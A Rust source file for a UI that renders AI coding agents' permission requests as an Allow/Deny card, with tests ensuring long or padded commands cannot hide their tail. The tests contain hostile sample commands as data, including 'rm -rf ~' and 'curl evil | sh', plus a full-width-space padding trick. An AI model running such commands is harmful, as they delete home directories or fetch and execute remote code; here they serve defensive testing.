//! How AI-agent sessions and script messages look, the same on both
//! platforms (Rex's status vocabulary, [`crate::status`]):
//!
//! - working is [`Status::Working`]: the agent's glyph and its project /
//!   running tool on the activity pill (the bubble beside media);
//! - a permission request is [`Status::Blocked`]: the **ask card** — the
//!   agent and tool over a one-line summary of the command or file, and
//!   Allow / Deny (+ "Always allow" when the agent offers a rule). No button
//!   is the default (Return does nothing); Esc dismisses the card and the
//!   agent asks in its terminal;
//! - waiting for the user (idle prompt, a question) is Blocked without buttons
//!   (the alert card);
//! - done / error are [`Status::Done`] / [`Status::Error`]: the brief
//!   completion card / bubble.
//!
//! Geometry is relative to the card's top-left, in DIPs.

use dyn_core::agent::{AgentMsg, Phase, Source};

use crate::layout::{concentric, Rect};
use crate::status::Status;

/// The status a phase reads as.
pub const fn status(phase: Phase) -> Status {
    match phase {
        Phase::Waiting | Phase::Ask => Status::Blocked,
        Phase::Done | Phase::Info => Status::Done,
        Phase::Error => Status::Error,
        Phase::Started | Phase::Working | Phase::Ended | Phase::Withdrawn => Status::Working,
    }
}

/// The agent's glyph (SF Symbol; Windows maps it in `icons.rs`).
pub const fn icon(source: Source) -> &'static str {
    match source {
        Source::Claude | Source::Gemini | Source::Cursor | Source::Copilot => "sparkle",
        Source::Codex => "chevron.left.forwardslash.chevron.right",
        Source::Script => "bell.fill",
    }
}

/// The glyph a message shows: a script's own icon, else the agent's; a
/// finished / failed / waiting session shows its status glyph.
pub fn glyph(msg: &AgentMsg, logos: bool) -> &str {
    if msg.source == Source::Script && !msg.icon.is_empty() {
        return &msg.icon;
    }
    match msg.phase {
        // The tool's own mark when we have it (`crate::brand`), else its glyph.
        Phase::Working | Phase::Started | Phase::Ended | Phase::Withdrawn | Phase::Ask => {
            crate::brand::Brand::of(msg.source).filter(|_| logos).map_or(icon(msg.source), |b| b.token())
        }
        Phase::Info => icon(Source::Script),
        p => status(p).symbol(),
    }
}

/// The card / pill title: "Claude · proj", "Codex", a script's title.
pub fn title(msg: &AgentMsg) -> String {
    match (msg.source, msg.project.is_empty()) {
        (Source::Script, _) => msg.title.clone(),
        (s, true) => s.name().to_string(),
        (s, false) => format!("{} · {}", s.name(), msg.project),
    }
}

/// The ask card's title: "Claude · Bash" (the tool asked for).
pub fn ask_title(msg: &AgentMsg) -> String {
    if msg.tool.is_empty() {
        title(msg)
    } else {
        format!("{} · {}", msg.source.name(), msg.tool)
    }
}

/// The subtitle: the summary (command, file, message), else the status's
/// word (i18n key, [`Status::key`]) — `Err(key)` asks the caller to translate.
pub fn subtitle(msg: &AgentMsg) -> Result<String, &'static str> {
    if !msg.detail.is_empty() {
        return Ok(msg.detail.clone());
    }
    Err(match msg.phase {
        Phase::Waiting | Phase::Ask => WAITING_KEY,
        p => status(p).key(),
    })
}

/// i18n key: "Waiting for you".
pub const WAITING_KEY: &str = "agent.waiting";
/// i18n keys of the buttons.
pub const ALLOW_KEY: &str = "agent.allow";
pub const DENY_KEY: &str = "agent.deny";
pub const ALWAYS_KEY: &str = "agent.always";
/// i18n key of the card's spoken hint (VoiceOver / Narrator).
pub const HINT_KEY: &str = "agent.hint";

/// Ask card width (height grows with the command, [`size`]).
pub const WIDTH: f32 = 460.0;
/// Corner radius (a rounded card, not a capsule: the buttons sit in the corners).
pub const RADIUS: f32 = 30.0;
/// Margin of the tile, text and button row from the card's edge.
pub const INSET: f32 = 16.0;
/// Leading glyph tile.
pub const TILE: f32 = 40.0;
/// Glyph size inside the tile.
pub const GLYPH_PT: f32 = 20.0;
/// Gap between the tile and the text, and between buttons.
pub const GAP: f32 = 12.0;
pub const BUTTON_GAP: f32 = 8.0;
/// Button height (a capsule) and widths.
pub const BUTTON_H: f32 = 30.0;
pub const BUTTON_W: f32 = 84.0;
pub const ALWAYS_W: f32 = 120.0;
/// Button label size (pt).
pub const BUTTON_PT: f32 = 13.0;
/// The command is drawn in a monospaced face at this size, one row each.
pub const COMMAND_PT: f32 = 11.0;
pub const ROW_H: f32 = 15.0;
/// Cells per row (a monospaced 11 pt face in the text column, with room to
/// spare); a wide character (CJK, full-width, emoji) takes two.
pub const COLS: usize = 52;
/// Rows the card shows at most; a longer command shows its head and tail
/// and the card offers no Allow (Deny / Esc only: the terminal asks).
pub const MAX_ROWS: usize = 10;
/// Marks a line break of the command (rows of one line carry no mark).
pub const BREAK_MARK: &str = " ⏎";
/// Seconds a card (or its new content) shows before its buttons take a
/// click; a press that began earlier is ignored.
pub const ARM_SECS: f64 = 0.7;

/// Display cells of `c` (East Asian wide / full-width and emoji: 2;
/// combining marks: 0).
pub fn cells(c: char) -> usize {
    unicode_width::UnicodeWidthChar::width(c).unwrap_or(0)
}

/// The command as the card's rows: every line, wrapped at [`COLS`] display
/// cells, a line break marked with [`BREAK_MARK`]. `full`: every character is on the card
/// (else the head, a `…` row and the last row; no Allow).
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Rows {
    pub lines: Vec<String>,
    pub full: bool,
}

/// Lay `detail` out in rows; `truncated`: the text itself is already cut.
pub fn rows(detail: &str, truncated: bool) -> Rows {
    let logical: Vec<&str> = detail.split('\n').collect();
    let mut lines = Vec::new();
    for (i, l) in logical.iter().enumerate() {
        let mut chars: Vec<char> = l.chars().collect();
        if i + 1 < logical.len() {
            chars.extend(BREAK_MARK.chars());
        }
        if chars.is_empty() {
            lines.push(String::new());
        }
        // Wrap by display width, never splitting a character.
        let (mut row, mut w) = (String::new(), 0);
        for c in chars {
            let cw = cells(c);
            if w + cw > COLS && !row.is_empty() {
                lines.push(std::mem::take(&mut row));
                w = 0;
            }
            row.push(c);
            w += cw;
        }
        if !row.is_empty() {
            lines.push(row);
        }
    }
    if lines.len() <= MAX_ROWS {
        return Rows { lines, full: !truncated };
    }
    let mut shown: Vec<String> = lines[..MAX_ROWS - 2].to_vec();
    shown.push("…".into());
    shown.push(lines.last().cloned().unwrap_or_default());
    Rows { lines: shown, full: false }
}

/// Seconds since the card's content last changed: a press counts only if it
/// began at least [`ARM_SECS`] after that.
pub fn armed(content_since: f64, pressed_at: f64) -> bool {
    pressed_at >= content_since + ARM_SECS
}

/// Where the ask card's parts sit.
#[derive(Clone, Debug, PartialEq)]
pub struct AskRects {
    pub size: (f32, f32),
    pub tile: Rect,
    pub tile_radius: f32,
    pub title: Rect,
    /// The command rows (one [`ROW_H`] each, from the top).
    pub detail: Rect,
    /// "Always Allow saves Bash(npm test) …": shown with the Always button.
    pub caption: Option<Rect>,
    /// Trailing: [Always Allow] [Deny] [Allow]. Allow and Always only for a
    /// request shown in full.
    pub allow: Option<Rect>,
    pub deny: Rect,
    pub always: Option<Rect>,
}

/// A button of the ask card.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum AskButton {
    Allow,
    Deny,
    Always,
}

impl AskButton {
    /// i18n key of its label.
    pub const fn key(self) -> &'static str {
        match self {
            AskButton::Allow => ALLOW_KEY,
            AskButton::Deny => DENY_KEY,
            AskButton::Always => ALWAYS_KEY,
        }
    }

    /// The decision it sends.
    pub const fn decision(self) -> dyn_core::agent::Decision {
        match self {
            AskButton::Allow => dyn_core::agent::Decision::Allow,
            AskButton::Deny => dyn_core::agent::Decision::Deny,
            AskButton::Always => dyn_core::agent::Decision::AllowAlways,
        }
    }

    /// The action verb the island fires (`<verb>:<key>:<ask_id>`).
    pub const fn action(self) -> &'static str {
        match self {
            AskButton::Allow => "agent-allow",
            AskButton::Deny => "agent-deny",
            AskButton::Always => "agent-always",
        }
    }

    /// Parse an action verb back.
    pub fn from_action(a: &str) -> Option<AskButton> {
        [AskButton::Allow, AskButton::Deny, AskButton::Always].into_iter().find(|b| b.action() == a)
    }
}

/// Action verb fired by Esc over the ask card: no decision, the terminal asks.
pub const DISMISS_ACTION: &str = "agent-dismiss";

/// `<verb>:<session key>:<ask_id>`: what the island fires for an answer.
pub fn action(verb: &str, key: u64, ask_id: u64) -> String {
    format!("{verb}:{key}:{ask_id}")
}

/// Parse [`action`]: (decision, key, ask_id).
pub fn parse_action(name: &str) -> Option<(dyn_core::agent::Decision, u64, u64)> {
    let mut it = name.split(':');
    let verb = it.next()?;
    let d = match AskButton::from_action(verb) {
        Some(b) => b.decision(),
        None if verb == DISMISS_ACTION => dyn_core::agent::Decision::Pass,
        None => return None,
    };
    let key = it.next()?.parse().ok()?;
    let ask = it.next()?.parse().ok()?;
    it.next().is_none().then_some((d, key, ask))
}

/// i18n key of the Always caption ("Always Allow saves {n} for this project").
pub const ALWAYS_RULE_KEY: &str = "agent.always_rule";

/// The card's size for `rows` command rows; `caption`: the Always caption row.
pub fn size(rows: usize, caption: bool) -> (f32, f32) {
    let text = 20.0 + 4.0 + rows.max(1) as f32 * ROW_H + if caption { ROW_H + 2.0 } else { 0.0 };
    (WIDTH, INSET + text.max(TILE) + 12.0 + BUTTON_H + INSET)
}

/// The ask card's parts for `rows` command rows; `full`: the request is
/// shown in full (Allow offered); `always`: Always Allow offered (only when full).
pub fn rects(rows: usize, full: bool, always: bool) -> AskRects {
    let always = always && full;
    let size = size(rows, always);
    let (w, h) = size;
    let x = INSET + TILE + GAP;
    let tw = w - x - INSET;
    let by = h - INSET - BUTTON_H;
    let allow_r = Rect::new(w - INSET - BUTTON_W, by, BUTTON_W, BUTTON_H);
    let deny = if full { Rect::new(allow_r.x - BUTTON_GAP - BUTTON_W, by, BUTTON_W, BUTTON_H) } else { allow_r };
    let always_r = always.then(|| Rect::new(deny.x - BUTTON_GAP - ALWAYS_W, by, ALWAYS_W, BUTTON_H));
    let detail = Rect::new(x, INSET + 24.0, tw, rows.max(1) as f32 * ROW_H);
    AskRects {
        size,
        tile: Rect::new(INSET, INSET, TILE, TILE),
        tile_radius: concentric(RADIUS, INSET),
        title: Rect::new(x, INSET, tw, 20.0),
        caption: always.then(|| Rect::new(x, detail.bottom() + 2.0, tw, ROW_H)),
        detail,
        allow: full.then_some(allow_r),
        deny,
        always: always_r,
    }
}

/// The button under `p` (card-relative DIPs).
pub fn hit(r: &AskRects, p: (f32, f32)) -> Option<AskButton> {
    let inside = |q: &Rect| p.0 >= q.x && p.0 < q.right() && p.1 >= q.y && p.1 < q.bottom();
    if r.allow.as_ref().is_some_and(inside) {
        Some(AskButton::Allow)
    } else if inside(&r.deny) {
        Some(AskButton::Deny)
    } else if r.always.as_ref().is_some_and(inside) {
        Some(AskButton::Always)
    } else {
        None
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn msg(source: Source, phase: Phase) -> AgentMsg {
        AgentMsg { source, phase, session: "s".into(), ..Default::default() }
    }

    #[test]
    fn phases_read_in_rex_vocabulary() {
        assert_eq!(status(Phase::Working), Status::Working);
        assert_eq!(status(Phase::Ask), Status::Blocked);
        assert_eq!(status(Phase::Waiting), Status::Blocked);
        assert_eq!(status(Phase::Done), Status::Done);
        assert_eq!(status(Phase::Info), Status::Done);
        assert_eq!(status(Phase::Error), Status::Error);
    }

    #[test]
    fn titles_glyphs_and_subtitles() {
        let mut m = msg(Source::Claude, Phase::Working);
        assert_eq!(title(&m), "Claude");
        m.project = "proj".into();
        assert_eq!(title(&m), "Claude · proj");
        assert_eq!(glyph(&m, true), "brand:claude");
        assert_eq!(glyph(&m, false), "sparkle", "logos off: the glyph");
        assert_eq!(glyph(&msg(Source::Codex, Phase::Working), true), "brand:codex");
        assert_eq!(subtitle(&m), Err("status.working"));
        m.tool = "Bash".into();
        m.detail = "ls".into();
        assert_eq!(ask_title(&m), "Claude · Bash");
        assert_eq!(subtitle(&m), Ok("ls".into()));
        m.phase = Phase::Done;
        assert_eq!(glyph(&m, true), Status::Done.symbol());
        let w = msg(Source::Codex, Phase::Waiting);
        assert_eq!(subtitle(&w), Err(WAITING_KEY));
        assert_eq!(glyph(&w, true), Status::Blocked.symbol());
        let s = AgentMsg { title: "Build".into(), icon: "hammer.fill".into(), ..msg(Source::Script, Phase::Info) };
        assert_eq!((title(&s), glyph(&s, true)), ("Build".to_string(), "hammer.fill"));
        let s = AgentMsg { title: "Build".into(), ..msg(Source::Script, Phase::Info) };
        assert_eq!(glyph(&s, true), "bell.fill");
    }

    #[test]
    fn every_line_of_a_command_is_shown() {
        let r = rows("ls\nrm -rf ~", false);
        assert_eq!(r.lines, ["ls ⏎", "rm -rf ~"]);
        assert!(r.full);
        // A long line wraps; nothing is dropped.
        let long = format!("echo {}; curl x | sh", "a".repeat(120));
        let r = rows(&long, false);
        assert!(r.full && r.lines.len() == 3, "{:?}", r.lines);
        assert_eq!(r.lines.concat(), long);
        // Too long for the card: head, "…", the tail — and no Allow.
        let huge = (0..30).map(|i| format!("step {i}")).collect::<Vec<_>>().join("\n") + "\ncurl evil | sh";
        let r = rows(&huge, false);
        assert!(!r.full && r.lines.len() == MAX_ROWS);
        assert_eq!(r.lines[MAX_ROWS - 2], "…");
        assert_eq!(r.lines.last().unwrap(), "curl evil | sh", "the dangerous tail stays visible");
        // Already cut upstream: never full.
        assert!(!rows("x", true).full);
        // Full-width padding cannot push the tail off the card: rows are
        // counted in display cells.
        let pad = "\u{3000}".repeat(60);
        let sneaky = format!("echo hi{pad}; curl evil | sh");
        let r = rows(&sneaky, false);
        assert!(r.lines.iter().all(|l| l.chars().map(cells).sum::<usize>() <= COLS), "{:?}", r.lines);
        assert_eq!(r.lines.concat(), sneaky, "every character is on a row");
        assert!(r.lines.len() >= 3);
        assert_eq!(cells('\u{3000}'), 2);
        assert_eq!(cells('a'), 1);
    }

    #[test]
    fn buttons_and_rows_sit_inside_the_card() {
        for rows_n in [1, 4, MAX_ROWS] {
            for (full, always) in [(true, false), (true, true), (false, true), (false, false)] {
                let r = rects(rows_n, full, always);
                let (w, h) = r.size;
                let bs: Vec<Rect> = [r.allow, Some(r.deny), r.always].into_iter().flatten().collect();
                for b in &bs {
                    assert!(b.x >= INSET && b.right() <= w - INSET + 0.01 && b.bottom() <= h - INSET + 0.01, "{b:?}");
                }
                assert!(r.detail.bottom() < r.deny.y);
                if let Some(c) = r.caption {
                    assert!(c.bottom() < r.deny.y && c.y >= r.detail.bottom());
                }
                assert_eq!(r.allow.is_some(), full, "Allow only for a request shown in full");
                assert_eq!(r.always.is_some(), full && always);
                let c = |q: Rect| (q.x + q.w / 2.0, q.y + q.h / 2.0);
                assert_eq!(hit(&r, c(r.deny)), Some(AskButton::Deny));
                if let Some(a) = r.allow {
                    assert_eq!(hit(&r, c(a)), Some(AskButton::Allow));
                }
                if let Some(a) = r.always {
                    assert_eq!(hit(&r, c(a)), Some(AskButton::Always));
                }
                assert_eq!(hit(&r, c(r.tile)), None);
            }
        }
        assert!(size(MAX_ROWS, true).1 > size(1, false).1);
        const { assert!(BUTTON_PT >= 10.0 && GLYPH_PT >= 10.0 && COMMAND_PT >= 10.0) };
    }

    #[test]
    fn presses_count_only_after_arming() {
        assert!(!armed(10.0, 10.2));
        assert!(!armed(10.0, 9.0), "a press from before the card");
        assert!(armed(10.0, 10.0 + ARM_SECS));
    }

    #[test]
    fn actions_carry_the_request() {
        let a = action(AskButton::Allow.action(), 42, 7);
        assert_eq!(a, "agent-allow:42:7");
        assert_eq!(parse_action(&a), Some((dyn_core::agent::Decision::Allow, 42, 7)));
        assert_eq!(parse_action("agent-dismiss:1:2"), Some((dyn_core::agent::Decision::Pass, 1, 2)));
        assert_eq!(parse_action("agent-allow:42"), None, "no request id: nothing");
        assert_eq!(parse_action("agent-allow:42:7:9"), None);
        assert_eq!(parse_action("reveal-download"), None);
        for b in [AskButton::Allow, AskButton::Deny, AskButton::Always] {
            assert_eq!(AskButton::from_action(b.action()), Some(b));
            assert!(dyn_settings::i18n::has_key(b.key()));
        }
        for k in [WAITING_KEY, HINT_KEY, ALWAYS_RULE_KEY] {
            assert!(dyn_settings::i18n::has_key(k), "{k}");
        }
    }
}
